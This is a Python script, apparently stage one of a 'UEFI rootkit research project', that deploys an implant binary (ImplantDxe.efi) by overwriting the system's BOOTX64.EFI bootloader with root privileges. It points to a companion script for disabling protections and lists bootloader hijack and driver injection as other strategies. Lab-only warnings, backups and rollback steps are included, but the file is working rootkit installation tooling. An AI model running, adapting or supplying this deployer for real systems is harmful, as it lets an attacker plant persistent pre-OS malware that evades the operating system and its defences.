#!/usr/bin/env python3
"""
Stage 1: UEFI Payload Deployment Script

PURPOSE: Deploy custom UEFI DXE driver to EFI System Partition for pre-OS execution
SCOPE: Authorized security research in virtualized lab environments only
SAFETY: Designed for QEMU+OVMF - real hardware deployment may brick devices

DEPLOYMENT STRATEGIES:
1. Bootloader replacement (BOOTX64.EFI overwrite) - DEFAULT
2. Bootloader hijack (chainload original after payload)
3. Driver injection (add to driver execution order)
4. Boot option manipulation (bcdedit/efibootmgr)

USAGE: sudo ./deploy_payload.py [--backup] [--chainload] [--verify]
OUTPUT: Deployed payload with validation and backup

SAFETY FEATURES:
- Root privilege verification
- Payload integrity validation
- Automatic backup creation
- ESP mount verification
- Deployment confirmation prompt
- Rollback capability
"""

import os
import sys
import shutil
import hashlib
import argparse
import subprocess
from pathlib import Path
from datetime import datetime

COLOR_RED = '\033[0;31m'
COLOR_GREEN = '\033[0;32m'
COLOR_YELLOW = '\033[1;33m'
COLOR_BLUE = '\033[0;34m'
COLOR_RESET = '\033[0m'

ESP_PATH = "/boot/efi"
PAYLOAD_NAME = "ImplantDxe.efi"
PAYLOAD_SEARCH_PATHS = [
    "../stage2_uefi_payload/ImplantDxe.efi",
    "./ImplantDxe.efi",
    "../ImplantDxe.efi"
]

def print_banner():
    print(f"\n{COLOR_BLUE}", end='')
    print("╔════════════════════════════════════════════════════════╗")
    print("║  STAGE 1: UEFI Payload Deployment                     ║")
    print("║  UEFI Rootkit Research Project                         ║")
    print("║  [LAB ENVIRONMENT ONLY - AUTHORIZED TESTING]           ║")
    print("╚════════════════════════════════════════════════════════╝")
    print(f"{COLOR_RESET}\n")

def check_root():
    """Verify script is running with root privileges"""
    if os.geteuid() != 0:
        print(f"{COLOR_RED}[!] ERROR: This script must be run as root{COLOR_RESET}")
        print("    Usage: sudo ./deploy_payload.py")
        sys.exit(1)
    print(f"{COLOR_GREEN}[+] Running as root (UID=0){COLOR_RESET}")

def find_payload():
    """Locate UEFI payload binary"""
    print(f"\n[*] Searching for UEFI payload ({PAYLOAD_NAME})...")
    
    for path in PAYLOAD_SEARCH_PATHS:
        full_path = Path(path).resolve()
        if full_path.exists():
            print(f"{COLOR_GREEN}[+] Found payload: {full_path}{COLOR_RESET}")
            return str(full_path)
    
    print(f"{COLOR_RED}[!] ERROR: Payload not found!{COLOR_RESET}")
    print(f"\nSearched locations:")
    for path in PAYLOAD_SEARCH_PATHS:
        print(f"  - {Path(path).resolve()}")
    print(f"\n{COLOR_YELLOW}Build the payload first:{COLOR_RESET}")
    print("  $ cd ../stage2_uefi_payload")
    print("  $ ./build.sh")
    sys.exit(1)

def validate_payload(payload_path):
    """Validate UEFI payload structure and integrity"""
    print(f"\n[*] Validating payload integrity...")
    
    file_size = os.path.getsize(payload_path)
    print(f"    Size: {file_size} bytes ({file_size/1024:.2f} KB)")
    
    if file_size == 0:
        print(f"{COLOR_RED}[!] ERROR: Payload file is empty!{COLOR_RESET}")
        sys.exit(1)
    
    with open(payload_path, 'rb') as f:
        data = f.read()
    
    if len(data) < 64:
        print(f"{COLOR_RED}[!] ERROR: Payload too small to be valid EFI binary{COLOR_RESET}")
        sys.exit(1)
    
    if data[0:2] != b'MZ':
        print(f"{COLOR_YELLOW}[~] WARNING: Missing PE/COFF MZ signature (may not boot){COLOR_RESET}")
    else:
        print(f"{COLOR_GREEN}[+] Valid PE/COFF signature detected{COLOR_RESET}")
    
    md5_hash = hashlib.md5(data).hexdigest()
    sha256_hash = hashlib.sha256(data).hexdigest()
    
    print(f"    MD5:    {md5_hash}")
    print(f"    SHA256: {sha256_hash}")
    
    return True

def check_esp_mounted():
    """Verify EFI System Partition is mounted"""
    print(f"\n[*] Checking EFI System Partition...")
    
    if not os.path.exists(ESP_PATH):
        print(f"{COLOR_RED}[!] ERROR: ESP path does not exist: {ESP_PATH}{COLOR_RESET}")
        return False
    
    result = subprocess.run(['mountpoint', '-q', ESP_PATH])
    
    if result.returncode == 0:
        print(f"{COLOR_GREEN}[+] ESP mounted at: {ESP_PATH}{COLOR_RESET}")
        
        df_result = subprocess.run(['df', '-h', ESP_PATH], 
                                  capture_output=True, text=True)
        if df_result.returncode == 0:
            lines = df_result.stdout.strip().split('\n')
            if len(lines) > 1:
                print(f"    {lines[1]}")
        return True
    else:
        print(f"{COLOR_RED}[!] ERROR: ESP not mounted at {ESP_PATH}{COLOR_RESET}")
        print(f"\n{COLOR_YELLOW}Run the preparation script first:{COLOR_RESET}")
        print("  $ sudo ./disable_protections.sh")
        return False

def backup_original_bootloader(target_path):
    """Create backup of original bootloader"""
    if not os.path.exists(target_path):
        print(f"{COLOR_YELLOW}[~] No existing bootloader to backup{COLOR_RESET}")
        return None
    
    timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
    backup_path = f"{target_path}.backup_{timestamp}"
    
    print(f"\n[*] Creating backup of original bootloader...")
    try:
        shutil.copy2(target_path, backup_path)
        backup_size = os.path.getsize(backup_path)
        print(f"{COLOR_GREEN}[+] Backup created: {backup_path}{COLOR_RESET}")
        print(f"    Size: {backup_size} bytes ({backup_size/1024:.2f} KB)")
        
        with open(backup_path, 'rb') as f:
            backup_hash = hashlib.sha256(f.read()).hexdigest()
        print(f"    SHA256: {backup_hash}")
        
        return backup_path
    except Exception as e:
        print(f"{COLOR_RED}[!] ERROR creating backup: {e}{COLOR_RESET}")
        return None

def deploy_payload(payload_path, target_path, chainload=False):
    """Deploy UEFI payload to ESP"""
    print(f"\n[*] Deploying payload...")
    print(f"    Source: {payload_path}")
    print(f"    Target: {target_path}")
    
    os.makedirs(os.path.dirname(target_path), exist_ok=True)
    
    try:
        if chainload:
            print(f"{COLOR_YELLOW}[*] Chainload mode not yet implemented (TODO){COLOR_RESET}")
            print("    Deploying as direct replacement...")
        
        shutil.copy2(payload_path, target_path)
        
        if os.path.exists(target_path):
            deployed_size = os.path.getsize(target_path)
            print(f"{COLOR_GREEN}[+] Successfully deployed payload{COLOR_RESET}")
            print(f"    Size: {deployed_size} bytes ({deployed_size/1024:.2f} KB)")
            
            os.chmod(target_path, 0o755)
            print(f"    Permissions: 0755")
            
            with open(target_path, 'rb') as f:
                deployed_hash = hashlib.sha256(f.read()).hexdigest()
            print(f"    SHA256: {deployed_hash}")
            
            return True
        else:
            print(f"{COLOR_RED}[!] ERROR: Deployment failed (file not found after copy){COLOR_RESET}")
            return False
            
    except Exception as e:
        print(f"{COLOR_RED}[!] ERROR during deployment: {e}{COLOR_RESET}")
        return False

def verify_deployment(target_path, original_payload_path):
    """Verify deployed payload matches source"""
    print(f"\n[*] Verifying deployment...")
    
    if not os.path.exists(target_path):
        print(f"{COLOR_RED}[!] Verification FAILED: Target file missing{COLOR_RESET}")
        return False
    
    with open(original_payload_path, 'rb') as f:
        original_hash = hashlib.sha256(f.read()).hexdigest()
    
    with open(target_path, 'rb') as f:
        deployed_hash = hashlib.sha256(f.read()).hexdigest()
    
    if original_hash == deployed_hash:
        print(f"{COLOR_GREEN}[+] Verification SUCCESS: Hashes match{COLOR_RESET}")
        print(f"    SHA256: {deployed_hash}")
        return True
    else:
        print(f"{COLOR_RED}[!] Verification FAILED: Hash mismatch{COLOR_RESET}")
        print(f"    Original:  {original_hash}")
        print(f"    Deployed:  {deployed_hash}")
        return False

def show_esp_layout():
    """Display current ESP directory structure"""
    print(f"\n{COLOR_BLUE}[*] Current ESP layout:{COLOR_RESET}")
    
    result = subprocess.run(['tree', '-L', '3', ESP_PATH], 
                           capture_output=True, text=True)
    
    if result.returncode == 0:
        print(result.stdout)
    else:
        result = subprocess.run(['find', ESP_PATH, '-type', 'f'], 
                               capture_output=True, text=True)
        if result.returncode == 0:
            files = result.stdout.strip().split('\n')
            for f in files[:20]:
                print(f"  {f}")
            if len(files) > 20:
                print(f"  ... and {len(files)-20} more files")

def print_post_deployment():
    """Print post-deployment instructions"""
    print(f"\n{COLOR_BLUE}╔════════════════════════════════════════════════════════╗{COLOR_RESET}")
    print(f"{COLOR_BLUE}║  DEPLOYMENT COMPLETE                                   ║{COLOR_RESET}")
    print(f"{COLOR_BLUE}╚════════════════════════════════════════════════════════╝{COLOR_RESET}")
    print()
    print(f"{COLOR_GREEN}[✓] UEFI payload deployed successfully{COLOR_RESET}")
    print()
    print(f"{COLOR_YELLOW}NEXT STEPS:{COLOR_RESET}")
    print(f"  1. {COLOR_RED}REBOOT the system{COLOR_RESET}")
    print(f"  2. Payload will execute during UEFI boot phase (before OS)")
    print(f"  3. Watch for \"[+] UEFI IMPLANT ACTIVE\" message")
    print(f"  4. Check serial output in QEMU: add -serial stdio to qemu command")
    print()
    print(f"{COLOR_YELLOW}SAFETY REMINDERS:{COLOR_RESET}")
    print(f"  - This is for LAB TESTING ONLY (QEMU/OVMF)")
    print(f"  - DO NOT deploy to real hardware without backup")
    print(f"  - Original bootloader backed up with .backup_* suffix")
    print()
    print(f"{COLOR_YELLOW}ROLLBACK PROCEDURE:{COLOR_RESET}")
    print(f"  $ sudo cp /boot/efi/EFI/BOOT/BOOTX64.EFI.backup_* \\")
    print(f"           /boot/efi/EFI/BOOT/BOOTX64.EFI")
    print()

def main():
    parser = argparse.ArgumentParser(description="Deploy UEFI rootkit payload")
    parser.add_argument('--backup', action='store_true', 
                       help='Create backup before deployment (default)')
    parser.add_argument('--no-backup', action='store_true',
                       help='Skip backup creation')
    parser.add_argument('--chainload', action='store_true',
                       help='Chainload original bootloader after payload (TODO)')
    parser.add_argument('--verify', action='store_true', default=True,
                       help='Verify deployment integrity (default)')
    parser.add_argument('--target', default=f"{ESP_PATH}/EFI/BOOT/BOOTX64.EFI",
                       help='Target deployment path')
    parser.add_argument('--yes', '-y', action='store_true',
                       help='Skip confirmation prompt')
    
    args = parser.parse_args()
    
    print_banner()
    check_root()
    
    payload_path = find_payload()
    validate_payload(payload_path)
    
    if not check_esp_mounted():
        sys.exit(1)
    
    target_path = args.target
    
    if not args.yes:
        print(f"\n{COLOR_YELLOW}═══════════════════════════════════════════════════════{COLOR_RESET}")
        print(f"{COLOR_YELLOW}WARNING: You are about to deploy a UEFI rootkit payload{COLOR_RESET}")
        print(f"{COLOR_YELLOW}═══════════════════════════════════════════════════════{COLOR_RESET}")
        print(f"\n  This will REPLACE the bootloader at: {target_path}")
        print(f"  Target system: {ESP_PATH}")
        print(f"  This is IRREVERSIBLE without backup")
        print()
        
        response = input("  Type 'YES' to proceed: ")
        if response != "YES":
            print(f"\n{COLOR_RED}[!] Deployment cancelled by user{COLOR_RESET}")
            sys.exit(0)
    
    if not args.no_backup:
        backup_path = backup_original_bootloader(target_path)
    
    if deploy_payload(payload_path, target_path, args.chainload):
        if args.verify:
            if not verify_deployment(target_path, payload_path):
                print(f"\n{COLOR_RED}[!] DEPLOYMENT FAILED VERIFICATION!{COLOR_RESET}")
                sys.exit(1)
        
        show_esp_layout()
        print_post_deployment()
        sys.exit(0)
    else:
        print(f"\n{COLOR_RED}[!] DEPLOYMENT FAILED{COLOR_RESET}")
        sys.exit(1)

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n{COLOR_RED}[!] Interrupted by user{COLOR_RESET}")
        sys.exit(130)
    except Exception as e:
        print(f"\n{COLOR_RED}[!] Unexpected error: {e}{COLOR_RESET}")
        import traceback
        traceback.print_exc()
        sys.exit(1)
